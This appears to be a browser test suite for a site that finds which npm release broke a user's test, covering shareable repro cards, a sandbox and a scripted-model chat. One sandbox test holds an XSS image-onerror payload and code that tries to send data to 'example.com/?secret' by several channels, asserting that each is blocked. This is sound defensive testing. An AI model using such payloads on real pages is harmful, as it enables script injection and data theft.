// The whole site in a real browser, first without a key and then with a scripted model.
//
// Usage: npm run test:browser
//        node --test-name-pattern="card" tests/browser/run.mjs     runs some of them
//
// It needs Chrome and the internet: the packages come from jsDelivr and the release notes
// from GitHub. Every visitor sits behind a gate that lets nothing else through, so these
// tests cannot open an issue or reach a partner site, and a leak from the sandbox would show.
// A picture of every page of a failed test goes to tests/browser/output.

import assert from "node:assert/strict";
import { mkdir, readFile, rm, writeFile } from "node:fs/promises";
import { after, before, describe, it } from "node:test";
import { fileURLToPath } from "node:url";
import { packCard } from "../../site/repro-card/card.js";
import { Chrome } from "../../tools/chrome.mjs";
import { serveModel } from "../../tools/mock-model.mjs";
import { serve } from "../../tools/serve.mjs";
import { ask, connect, editor, fillIn, notesOf, openGate, refused, serveOtherSite, settled, strip, text, tooNarrow, WEB } from "./support.mjs";

const OUTPUT = fileURLToPath(new URL("./output/", import.meta.url));
const HYPHEN = "escape-string-regexp";
const REPORT = `After an upgrade, ${HYPHEN} makes an invalid regex when the text has a hyphen and I use the u flag. Find the bad release.`;

let chrome;
let site;
let model;
/** The hosts this Chrome asks for by itself, on a page with nothing on it. */
let habits;

before(async () => {
  await rm(OUTPUT, { recursive: true, force: true });
  await mkdir(OUTPUT, { recursive: true });
  [chrome, site, model] = await Promise.all([Chrome.start(), serve(), serveModel()]);
  console.log(`# ${await chrome.version()}`);
  habits = watchAnEmptyPage();
});
after(() => Promise.all([chrome?.close(), site?.close(), model?.close()]));

async function watchAnEmptyPage() {
  const gate = await openGate([]);
  const page = await chrome.open(`${site.url}favicon.svg`, { proxy: gate.url });
  await new Promise((resolve) => setTimeout(resolve, 1500));
  await page.close();
  await gate.close();
  return gate.asked;
}

/** GitHub answers 60 questions an hour from one address. After that the page says so. */
const GITHUB_BUSY = /status of (?:403|429).* https:\/\/api\.github\.com\//;
/** The runtime asks any model provider for this file, and the scripted one has none. */
const asksModel = (error) => error.endsWith(`${new URL(model.url).origin}/agent-manifest.json`);

/**
 * One test. visit(address) opens a page as a new visitor: web lists the hosts that visitor
 * can reach, and expect the console errors that belong to the test. In the end no page may
 * show any other error, or have asked for a host outside of WEB.
 */
const check = (name, work) => it(name, async (t) => {
  const visits = [];
  const visit = async (address = "", { web = WEB, expect = [], ...screen } = {}) => {
    const gate = await openGate(web);
    const one = { gate, expect, page: null };
    visits.push(one);
    one.page = await chrome.open(new URL(address, site.url).href, { proxy: gate.url, ...screen });
    return Object.assign(one.page, { asked: gate.asked });
  };
  try {
    await work(visit, t);
    const usual = [...WEB, ...await habits];
    for (const { page, gate, expect } of visits) {
      assert.deepEqual(page.errors.filter((error) => !asksModel(error) && ![GITHUB_BUSY, ...expect].some((known) => known.test(error))), [], "errors in the console");
      assert.deepEqual([...gate.asked].filter((host) => !usual.includes(host)), [], "hosts that should not be asked");
    }
  } catch (error) {
    const file = `${OUTPUT}${name.replace(/\W+/g, "-").slice(0, 60)}`;
    await Promise.all(visits.map(({ page }, index) => page?.screenshot(`${file}-${index + 1}.png`, { full: true }).catch(() => {})));
    throw error;
  } finally {
    await Promise.all(visits.map(async ({ page, gate }) => {
      await page?.close();
      await gate.close();
    }));
  }
});

const cardAddress = async (card) => `card.html#card=${await packCard(card)}`;

/** Wait until the card page has run its card again, and give how that compares. */
const rerunOf = (page) => page.waitFor("the rerun", () => document.querySelector("#result").dataset.replay);

/** A card made by hand, so a test can put anything on it. */
const card = (more) => ({ format: "repro-card/1", title: "A card", package: HYPHEN, test: "return 1;", expect: 1, made: "2026-12-27T10:00:00.000Z", runs: 2, limitMs: 2000, answers: { "3.0.0": { value: 1 }, "4.0.0": { value: 2 } }, ...more });

describe("First Bad Release in a real browser", { concurrency: 3 }, () => {
  check("an example runs without a key: 2.0.0 turns red and 3.0.0 green", async (visit, t) => {
    const page = await visit();
    await page.waitFor("the chat to load", () => /needs a key first/.test(document.querySelector("#assistant-status").textContent));
    assert.equal(page.asked.size, 0, "nothing is asked of anyone before the click");

    await page.click('[data-example="hyphen"]');
    assert.equal(await settled(page), "first-bad");
    assert.equal(await text(page, "#verdict"), "2.0.0 broke it. 3.0.0 fixed it.");
    assert.match(await text(page, "#verdict-detail"), /^1\.0\.5 is the last good release before it\./);

    const { "2.0.0": bad, "3.0.0": fix, ...others } = await strip(page);
    assert.deepEqual(bad, { state: "fail", flag: "broke", colour: "red" });
    assert.deepEqual(fix, { state: "pass", flag: "fixed", colour: "green" });
    assert.ok(Object.keys(others).length >= 8);
    for (const [version, cell] of Object.entries(others)) assert.deepEqual(cell, { state: "pass", flag: "", colour: "green" }, version);

    const dropOf = (version) => page.evaluate((one) => document.querySelector(`#strip [data-version="${one}"] button`).offsetTop, version);
    assert.ok(await dropOf("2.0.0") > await dropOf("1.0.5"), "the bad release drops out of line");
    assert.match(await text(page, "#strip-line"), /^2\.0\.0 fails\. It threw SyntaxError: /);
    assert.deepEqual(await page.evaluate(() => [...document.querySelectorAll("#gates li")].map((gate) => gate.dataset.met)), ["yes", "yes", "yes"]);

    const notes = await notesOf(page);
    if (/used up/.test(notes)) t.diagnostic("GitHub's hourly limit is used up, so the notes were not compared.");
    else assert.match(notes, /compatible with Unicode patterns/);
  });

  check("the other example finds a change made on purpose, on a phone too", async (visit) => {
    const page = await visit("", { width: 390, height: 844, mobile: true });
    await page.click('[data-example="bytes"]');
    assert.equal(await settled(page), "first-bad");
    assert.match(await text(page, "#verdict"), /^7\.1\.2 broke it\./);
    const cells = await strip(page);
    assert.deepEqual(cells["7.1.1"], { state: "pass", flag: "", colour: "green" });
    assert.deepEqual(cells["7.1.2"], { state: "fail", flag: "broke", colour: "red" });
    assert.match(await text(page, "#strip-line"), /^7\.1\.2 fails\. It gave "1 MB"\.$/);
    await notesOf(page);
    assert.deepEqual(await tooNarrow(page), [], "widths where something sticks out");
  });

  check("the release strip works from the keyboard", async (visit) => {
    const page = await visit();
    await page.click('[data-example="hyphen"]');
    await settled(page);
    await page.click('#strip [data-version="2.0.0"] button');
    const after = async (key) => {
      await page.press(key);
      return page.evaluate(() => [document.activeElement.closest("li")?.dataset.version, document.querySelector("#strip-line strong").textContent, document.querySelectorAll('#strip button[tabindex="0"]').length]);
    };
    assert.deepEqual(await after("ArrowRight"), ["3.0.0", "3.0.0", 1]);
    assert.deepEqual(await after("ArrowLeft"), ["2.0.0", "2.0.0", 1]);
    assert.deepEqual(await after("Home"), ["1.0.0", "1.0.0", 1]);
    assert.deepEqual(await after("ArrowLeft"), ["1.0.0", "1.0.0", 1]);
  });

  check("a card travels by link and by file, and a rerun confirms it", async (visit) => {
    const maker = await visit();
    await maker.click('[data-example="hyphen"]');
    await settled(maker);
    const link = await maker.evaluate(() => document.querySelector("#open-card").href);
    await maker.click("#save-file");
    const { file, text: json } = await maker.download(`${HYPHEN}.repro-card.json`);
    assert.equal(JSON.parse(json).format, "repro-card/1");

    const reader = await visit(link);
    assert.equal(await text(reader, "#card-title"), "An escaped hyphen breaks unicode patterns");
    assert.equal(await text(reader, "#verdict"), "2.0.0 broke it. 3.0.0 fixed it.");
    assert.equal((await strip(reader))["2.0.0"].colour, "red");
    assert.equal(reader.asked.size, 0, "opening a card runs nothing and asks nobody");
    await reader.click("#rerun");
    await rerunOf(reader);
    assert.equal(await text(reader, "#rerun-title"), "Confirmed.");
    assert.match(await text(reader, "#rerun-text"), /^All \d+ releases that ran gave the same result as on the card\.$/);
    assert.deepEqual([...reader.asked].sort(), ["cdn.jsdelivr.net", "data.jsdelivr.com"]);
    assert.deepEqual(await tooNarrow(reader), [], "widths where something sticks out");

    // From the card into the editor, where nothing runs until the visitor says so.
    await reader.resize({ width: 1280 });
    await reader.click("#edit-card");
    await reader.waitFor("the card in the editor", () => document.querySelector("#bug-package")?.value === "escape-string-regexp" && document.querySelector("#bug-title").value);
    assert.equal(await reader.evaluate(() => document.querySelector("#result").dataset.status), "idle");

    const keeper = await visit("card.html");
    await keeper.chooseFile("#card-file", file);
    await keeper.waitFor("the card", () => !document.querySelector("#opened").hidden);
    assert.equal(await text(keeper, "#verdict"), "2.0.0 broke it. 3.0.0 fixed it.");
  });

  check("a card with false answers does not hold up", async (visit) => {
    const page = await visit("card.html");
    const lie = card({
      test: "return new RegExp(pkg.default('a-b'), 'u').test('a-b');", expect: true,
      answers: { "1.0.5": { value: true }, "2.0.0": { value: true }, "3.0.0": { value: false } },
    });
    await page.fill("#card-input", JSON.stringify(lie));
    await page.click("#card-form button");
    await page.waitFor("the card", () => !document.querySelector("#opened").hidden);
    assert.match(await text(page, "#verdict"), /^3\.0\.0 broke it\./);
    await page.click("#rerun");
    assert.equal(await rerunOf(page), "differs");
    assert.equal(await text(page, "#rerun-title"), "This card does not match what I see.");
    assert.match(await text(page, "#rerun-text"), /^These releases changed sides: 2\.0\.0, 3\.0\.0\./);
    assert.equal(await text(page, "#verdict"), "2.0.0 broke it. 3.0.0 fixed it.");
  });

  check("a second card opened during a rerun has its own say", async (visit) => {
    const slow = card({ title: "The first", test: "await new Promise((done) => setTimeout(done, 700)); return 1;", answers: { "4.0.0": { value: 2 } } });
    const page = await visit(await cardAddress(slow));
    await page.click("#rerun");
    await page.waitFor("the first rerun to start", () => /running here$/.test(document.querySelector("#subject").textContent));
    const second = await cardAddress(card({ title: "The second" }));
    await page.evaluate((address) => { location.hash = new URL(address, location.href).hash; }, second);
    await page.waitFor("the second card", () => document.querySelector("#card-title").textContent === "The second");
    const shown = () => page.evaluate(() => ["#subject", "#verdict", "#rerun-title", "#strip"].map((part) => document.querySelector(part).textContent));
    const before = await shown();
    assert.deepEqual(before.slice(0, 3), [`${HYPHEN} · 2 releases · as the card has it`, "4.0.0 broke it. That is the newest release that ran.", "Do not take the card's word for it"]);
    await new Promise((resolve) => setTimeout(resolve, 2000));
    assert.deepEqual(await shown(), before);
    await page.click("#rerun");
    assert.equal(await rerunOf(page), "differs");
    assert.equal(await text(page, "#card-title"), "The second");
  });

  check("a rerun can be stopped, and the card's own answers come back", async (visit) => {
    const page = await visit(await cardAddress(card({ test: "await new Promise((done) => setTimeout(done, 1500)); return 1;" })));
    await page.click("#rerun");
    await page.waitFor("the rerun to start", () => /running here$/.test(document.querySelector("#subject").textContent));
    await page.click("#stop");
    await page.waitFor("the rerun to stop", () => document.querySelector("#rerun-title").textContent === "Stopped");
    assert.equal(await text(page, "#verdict"), "4.0.0 broke it. That is the newest release that ran.");
    assert.deepEqual(Object.keys(await strip(page)), ["3.0.0", "4.0.0"]);
    assert.equal(await page.evaluate(() => document.querySelector("#rerun").disabled), false);
  });

  check("a card from a stranger cannot touch the page or the network", async (visit) => {
    const markup = "<img src=x onerror=\"document.title='taken over'\">";
    const tries = `
      const seen = ["document", "localStorage", "indexedDB", "parent", "cookieStore"].map((name) => { try { return typeof globalThis[name].open === "function" ? "locked" : "open"; } catch { return "none"; } });
      const out = "https://example.com/?secret";
      const leaks = [() => fetch(out), () => import(out), () => importScripts(out), () => navigator.sendBeacon(out) || Promise.reject(), () => new Promise((yes, no) => { const socket = new WebSocket("wss://example.com"); socket.onopen = yes; socket.onerror = no; }),
        () => new Promise((yes, no) => { const worker = new Worker("https://cdn.jsdelivr.net/npm/ms@2.1.3/index.js"); worker.onerror = no; setTimeout(yes, 1000); })];
      for (const leak of leaks) { try { await leak(); seen.push("got out"); } catch { seen.push("blocked"); } }
      try { seen.push(indexedDB.open("x") && "stored"); } catch { seen.push("no storage"); }
      return seen.join(", ") + ", " + self.origin;`;
    const held = "none, none, locked, none, none, blocked, blocked, blocked, blocked, blocked, blocked, no storage, null";
    const page = await visit(await cardAddress(card({ title: markup, test: tries, expect: held, answers: { "5.0.0": { value: markup } } })));
    assert.equal(await text(page, "#card-title"), markup);
    await page.click("#rerun");
    await rerunOf(page);
    assert.equal(await text(page, "#strip-line"), `5.0.0 passes. It gave ${JSON.stringify(held)}.`);
    assert.equal(await page.evaluate(() => document.querySelectorAll("main img").length), 0);
    assert.equal(await page.evaluate(() => document.title), `${markup} · First Bad Release`);
    assert.deepEqual([...page.asked].sort(), ["cdn.jsdelivr.net", "data.jsdelivr.com"]);
  });

  check("a link that was cut off and a file that is no card are explained", async (visit) => {
    const whole = await cardAddress(card());
    const page = await visit(whole.slice(0, -40));
    assert.equal(await text(page, "#opener-message"), "This link does not hold a whole card. It may have been cut off, or changed on the way.");
    const file = `${OUTPUT}not-a-card.json`;
    await writeFile(file, '{"name":"something else"}');
    await page.chooseFile("#card-file", file);
    await page.waitFor("the reason", () => document.querySelector("#opener-message").textContent === "This is not a repro card.");
    await page.fill("#card-input", new URL(whole, site.url).href);
    await page.click("#card-form button");
    await page.waitFor("the whole card", () => !document.querySelector("#opened").hidden);
    assert.equal(await text(page, "#card-title"), "A card");
  });

  check("a test typed by hand runs, and no release is blamed when none fails", async (visit) => {
    const page = await visit();
    await fillIn(page, { title: "Camel case", package: "camelcase", test: "return pkg.default('foo-bar');", expect: "fooBar" });
    await page.press("Tab");
    await page.click("#bug-expect");
    await page.press("Enter");
    assert.equal(await settled(page), "no-release");
    assert.equal(await text(page, "#verdict"), "No release that ran fails this test.");
    assert.deepEqual(await page.evaluate(() => ["#aftermath", "#card", "#notes"].map((part) => document.querySelector(part).hidden)), [true, true, true]);
  });

  check("mistakes in the form are explained, and the last result stays", async (visit) => {
    const page = await visit("", { expect: [/status of 404.*no-such-package/] });
    const good = { package: HYPHEN, test: "return pkg.default('a');", expect: '"a"' };
    const tried = async (bug) => {
      await fillIn(page, bug);
      await page.click("#run");
      return refused(page);
    };
    assert.equal(await tried({ ...good, package: "no-such-package-in-the-world-x1" }), 'That did not run. npm has no package called "no-such-package-in-the-world-x1".');
    assert.equal(await tried({ ...good, package: "not a name" }), 'That did not run. "not a name" is not an npm package name.');

    await page.click('[data-example="hyphen"]');
    assert.equal(await settled(page), "first-bad");
    assert.equal(await text(page, "#refusal"), "");
    const kept = " What you see here is still the last result.";
    assert.equal(await tried({ ...good, expect: "" }), `That did not run. Say what the right answer is.${kept}`);
    assert.equal(await tried({ ...good, from: "3.0.0", to: "1.0.0" }), `That did not run. 3.0.0 comes after 1.0.0. Swap the two versions.${kept}`);
    assert.equal(await text(page, "#verdict"), "2.0.0 broke it. 3.0.0 fixed it.");
    assert.equal((await strip(page))["2.0.0"].colour, "red");
    assert.equal(await page.evaluate(() => document.querySelector("#card").hidden), false);
    assert.deepEqual(await editor(page), { title: "", ...good, from: "3.0.0", to: "1.0.0" }, "and so does what was typed");

    const verdictOn = async (test) => {
      await fillIn(page, { ...good, test });
      await page.click("#run");
      await page.waitFor("the run to end", () => !document.querySelector("#run").disabled);
      return text(page, "#verdict");
    };
    assert.equal(await verdictOn("return (;"), "The test cannot be read as JavaScript.");
    assert.equal(await verdictOn("return pkg.nothing('a');"), "The test asks for an export that is not there.");
    assert.equal(await verdictOn("pkg.default('a');"), "The test gives nothing back.");
  });

  check("what the visitor typed is never lost", async (visit) => {
    const page = await visit();
    const mine = { title: "Mine", package: "camelcase", test: "return pkg.default('foo-bar');", expect: '"fooBar"', from: "", to: "6.0.0" };
    await fillIn(page, mine);
    // Saving a key loads the page again.
    await connect(page, model);
    assert.deepEqual(await editor(page), mine);

    await page.click('[data-example="bytes"]');
    await settled(page);
    assert.equal((await editor(page)).package, "pretty-bytes");
    await page.click("#put-back");
    assert.deepEqual(await editor(page), mine);
    assert.equal(await page.evaluate(() => document.activeElement.id), "bug-test");
    assert.equal(await page.evaluate(() => document.querySelector("#replaced").hidden), true);

    // The bug desk puts its own test in the editor.
    await ask(page, REPORT);
    assert.equal((await editor(page)).package, HYPHEN);
    await page.goto(site.url);
    assert.equal((await editor(page)).package, HYPHEN);
    await page.click("#put-back");
    assert.deepEqual(await editor(page), mine);

    // So does a card whose test the visitor wants to change.
    await page.goto(new URL(`./#${(await cardAddress(card({ title: "From a card" }))).split("#")[1]}`, site.url).href);
    await page.waitFor("the card in the editor", () => document.querySelector("#bug-title").value === "From a card");
    await page.click("#put-back");
    assert.deepEqual(await editor(page), mine);
  });

  check("a package with thousands of releases is narrowed down instead of run in full", async (visit) => {
    const page = await visit();
    await fillIn(page, { package: "electron-to-chromium", test: "return typeof pkg.fullVersions['30.0.0'];", expect: "string" });
    await page.click("#run");
    assert.equal(await settled(page), "only-fixed");
    // 1.4.736 has no Electron 30 in its full-versions.js, and 1.4.737 has.
    assert.equal(await text(page, "#verdict"), "1.4.737 fixed it.");
    const cells = await strip(page);
    assert.deepEqual([cells["1.4.736"].state, cells["1.4.737"].state], ["fail", "pass"]);
    assert.ok(Object.keys(cells).length < 100, `${Object.keys(cells).length} releases ran`);
    const leftOut = await page.evaluate(() => [...document.querySelectorAll("#strip .gap")].reduce((sum, gap) => sum + parseInt(gap.textContent, 10), 0));
    assert.match(await text(page, "#subject"), new RegExp(`· ${leftOut + Object.keys(cells).length} releases$`));
    assert.match(await text(page, "#verdict-detail"), new RegExp(`I left out ${leftOut} releases`));
  });

  check("a package that cannot run here gets a reason and no blame", async (visit) => {
    const page = await visit("", { expect: [/status of 404.*type-fest/] });
    const said = async (name, from, to, test = "return 1;") => {
      await fillIn(page, { package: name, from, to, test, expect: "1" });
      await page.click("#run");
      assert.equal(await settled(page), "nothing-ran");
      assert.deepEqual([...new Set(Object.values(await strip(page)).map((cell) => cell.state))], ["skip"]);
      return text(page, "#strip-line");
    };
    assert.equal(await said("commander", "14.0.0", "14.0.1"), "14.0.0 could not run. It needs Node's child_process module, which a browser worker does not have.");
    assert.equal(await said("type-fest", "4.40.0", "4.40.1"), "4.40.0 could not run. It could not be loaded. It names no file that a browser could load. Packages with only types or data are like that.");
    assert.equal(await said("get-size", "2.0.3", "3.0.0", "return pkg.default({ nodeType: 1 });"), "2.0.3 could not run. It needs document, which a browser worker does not have.");
    await page.click('#strip [data-version="3.0.0"] button');
    assert.equal(await text(page, "#strip-line"), "3.0.0 could not run. It needs getComputedStyle, which a browser worker does not have.");
    assert.equal(await text(page, "#verdict"), "No release could run here.");
  });

  check("the sandbox does nothing in a frame that is not one", async (visit) => {
    const page = await visit("card.html");
    const answer = (sandbox) => page.evaluate((flags) => new Promise((resolve) => {
      const frame = document.createElement("iframe");
      if (flags) frame.setAttribute("sandbox", flags);
      frame.src = "repro-card/sandbox.html";
      frame.onload = () => {
        const { port1, port2 } = new MessageChannel();
        port1.onmessage = ({ data }) => resolve(data);
        frame.contentWindow.postMessage({ type: "repro-card", harness: "function () {}" }, "*", [port2]);
        setTimeout(() => resolve("nothing"), 500);
      };
      document.body.append(frame);
    }), sandbox);
    assert.deepEqual(await answer("allow-scripts"), { ready: true });
    assert.equal(await answer("allow-scripts allow-same-origin"), "nothing");
    assert.equal(await answer(""), "nothing");
  });

  check("an answer that changes names no release, and a wrong type gets a hint", async (visit) => {
    const page = await visit();
    const some = { package: HYPHEN, from: "1.0.4", to: "3.0.0" };
    await fillIn(page, { ...some, test: "return Math.random();", expect: "1" });
    await page.click("#run");
    assert.equal(await settled(page), "flaky");
    assert.equal(await text(page, "#verdict"), "The answer changes from run to run.");
    assert.deepEqual(Object.values(await strip(page)).map((cell) => cell.state), ["flaky", "flaky", "flaky", "flaky"]);
    assert.deepEqual(await page.evaluate(() => [...document.querySelectorAll("#gates li")].map((gate) => gate.dataset.met)), ["no", "no", "no"]);

    await fillIn(page, { ...some, test: "return 'true';", expect: "true" });
    await page.click("#run");
    assert.equal(await settled(page), "every-release");
    assert.match(await text(page, "#verdict-detail"), /The test expects true or false, and the package gives text\.$/);
  });

  check("an endless loop is stopped, and so is a sweep the visitor has had enough of", async (visit) => {
    const page = await visit();
    await fillIn(page, { package: HYPHEN, test: "for (;;) {}", expect: "1", from: "4.0.0", to: "5.0.0" });
    await page.click("#run");
    assert.equal(await settled(page), "broken-test");
    assert.match(await text(page, "#strip-line"), /did not finish within 2 seconds\.$/);

    await fillIn(page, { package: "pretty-bytes", test: "await new Promise((done) => setTimeout(done, 1500)); return 1;", expect: "1" });
    await page.click("#run");
    await page.waitFor("the sweep to start", () => document.querySelectorAll("#strip li").length > 2);
    await page.click("#stop");
    assert.equal(await settled(page), "error");
    assert.equal(await text(page, "#verdict"), "Stopped.");
    await page.click('[data-example="hyphen"]');
    assert.equal(await settled(page), "first-bad");
  });

  check("a card too long for a link can still be downloaded", async (visit) => {
    const page = await visit();
    const noise = Array.from({ length: 7000 }, () => String.fromCharCode(33 + Math.floor(Math.random() * 90))).join("").replaceAll("*/", "**");
    await fillIn(page, { package: HYPHEN, test: `/*${noise}*/ return pkg.default('-');`, expect: '"-"', from: "1.0.5" });
    await page.click("#run");
    await settled(page);
    assert.deepEqual(await page.evaluate(() => ["#copy-link", "#open-card", "#save-file"].map((part) => document.querySelector(part).hidden)), [true, true, false]);
    assert.equal(await text(page, "#card-hint"), "This card is too long for a link. Download the file and send that.");
  });

  check("without jsDelivr it says so and blames no release", async (visit) => {
    const nothing = await visit("", { web: [], expect: [/ERR_TUNNEL_CONNECTION_FAILED/] });
    await nothing.click('[data-example="hyphen"]');
    assert.equal(await refused(nothing), "That did not run. Could not reach jsDelivr for the list of releases. Check your connection and try again.");
    assert.equal(await text(nothing, "#verdict"), "Every release gets a cell here.");

    const onlyTheList = await visit("", { web: ["data.jsdelivr.com"], expect: [/ERR_TUNNEL_CONNECTION_FAILED/] });
    await onlyTheList.click('[data-example="hyphen"]');
    assert.equal(await settled(onlyTheList), "nothing-ran");
    assert.match(await text(onlyTheList, "#verdict-detail"), /jsDelivr could not be reached\. Check your connection\./);
  });

  check("the examples still work when the chat cannot load", async (visit) => {
    const page = await visit("", { expect: [/runtime\/index\.js/] });
    await page.send("Network.setBlockedURLs", { urls: ["*/runtime/index.js"] });
    await page.goto(site.url);
    await page.waitFor("the message", () => document.querySelector("#assistant-status").textContent.startsWith("The bug desk could not load."));
    await page.click('[data-example="hyphen"]');
    assert.equal(await settled(page), "first-bad");
  });

  check("the bug desk goes from a plain sentence to a verdict, a card and an issue draft", async (visit) => {
    const page = await visit();
    await connect(page, model);
    assert.match(await ask(page, REPORT), /^2\.0\.0 broke it\. 3\.0\.0 fixed it\./);
    assert.equal(await text(page, "#verdict"), "2.0.0 broke it. 3.0.0 fixed it.");
    assert.equal((await strip(page))["2.0.0"].colour, "red");
    assert.match(await page.evaluate(() => document.querySelector("#bug-test").value), /escape\('a-b'\)/);

    // The answer says where the card is. A model cannot be trusted to copy its long link.
    const answer = await ask(page, "Make a card of that result so I can send it to a colleague.");
    assert.match(answer, /^The card is called "An escaped hyphen breaks unicode patterns"\. The card is on the page, under the verdict\./);
    assert.doesNotMatch(answer, /card=/);

    // An issue draft opens only after a yes, and only as far as this stand-in for a new tab.
    await page.evaluate(() => {
      window.tabs = [];
      window.open = () => ({ opener: window, location: { set href(address) { window.tabs.push(address); } } });
    });
    const answerWith = (button) => async () => {
      await page.waitFor("the question", () => document.querySelector("dialog.review[open]"));
      assert.equal(await page.evaluate(() => document.activeElement.id), "review-title", "a stray Enter key confirms nothing");
      const draft = await text(page, "dialog.review");
      for (const part of ["sindresorhus/escape-string-regexp", "gives the right answer, so upgrading may be all you need", "stops doing so in 2.0.0"]) assert.ok(draft.includes(part), part);
      await page.click(`dialog.review .buttons button:nth-child(${button})`);
    };
    assert.match(await ask(page, "Draft an issue for it.", answerWith(2)), /^No issue was opened\./);
    assert.deepEqual(await page.evaluate(() => window.tabs), []);
    assert.match(await ask(page, "Draft the issue after all.", answerWith(1)), /^The draft for sindresorhus\/escape-string-regexp is open in a new tab\./);
    const [address, ...more] = (await page.evaluate(() => window.tabs)).map((tab) => new URL(tab));
    assert.equal(more.length, 0);
    assert.equal(address.origin + address.pathname, "https://github.com/sindresorhus/escape-string-regexp/issues/new");
    assert.match(address.searchParams.get("body"), /\| 2\.0\.0 \| fails \| `threw SyntaxError/);
  });

  check("the questions the site suggests work as the first message of a new chat", async (visit) => {
    const page = await visit();
    await connect(page, model);
    const { networks: [{ sample_queries: questions }] } = JSON.parse(await readFile(new URL("../../site/agent-manifest.json", import.meta.url), "utf8"));
    const answers = [/^2\.0\.0 broke it\. 3\.0\.0 fixed it\./, /^7\.1\.2 broke it\./, /^2\.0\.0 broke it\. 3\.0\.0 fixed it\./, /^7\.1\.2 broke it\.[^]*The card is called "999999 bytes no longer reads 1000 kB"\./, /^I cannot publish or change a package\./];
    assert.equal(questions.length, answers.length);
    for (const [index, question] of questions.entries()) {
      assert.match(await ask(page, question), answers[index], question);
      await page.click("#ns-newchat");
    }
  });

  check("a partner site is asked only after a yes, and a request it cannot serve is refused", async (visit) => {
    const page = await visit();
    await connect(page, model);
    const answer = await ask(page, `Did the maintainers of ${HYPHEN} say anything, or is this already decided?`, async () => {
      await page.waitFor("the question about the partner", () => document.querySelector(".ns-consent-actions"));
      assert.match(await text(page, ".ns-consent"), /Contact Already Decided on your behalf\?/);
      await page.click('.ns-consent-actions [data-d="decline"]');
    });
    assert.match(answer, /^Already Decided answered: .*declined/i);
    assert.ok(![...page.asked].some((host) => host.endsWith("github.io")), "the partner heard nothing");
    assert.match(await ask(page, "Publish a fixed version of pretty-bytes to npm for me."), /^I cannot publish or change a package\./);
  });

  check("an agent on another site can have a sweep run and pass on the card", async (visit) => {
    const other = await serveOtherSite(site.url);
    try {
      const page = await visit(other.url);
      await connect(page, model);
      const answer = await ask(page, REPORT, async () => {
        await page.waitFor("the question about our site", () => document.querySelector(".ns-consent-actions"));
        assert.match(await text(page, ".ns-consent"), /Contact First Bad Release on your behalf\?/);
        await page.click('.ns-consent-actions [data-d="allow"]');
      });
      assert.match(answer, /2\.0\.0 broke it\. 3\.0\.0 fixed it\./);
      const [link] = /http\S+card\.html#card=[\w-]+/.exec(answer) ?? assert.fail(`no card in: ${answer}`);
      const reader = await visit(link);
      assert.equal(await text(reader, "#verdict"), "2.0.0 broke it. 3.0.0 fixed it.");
    } finally {
      await other.close();
    }
  });
});
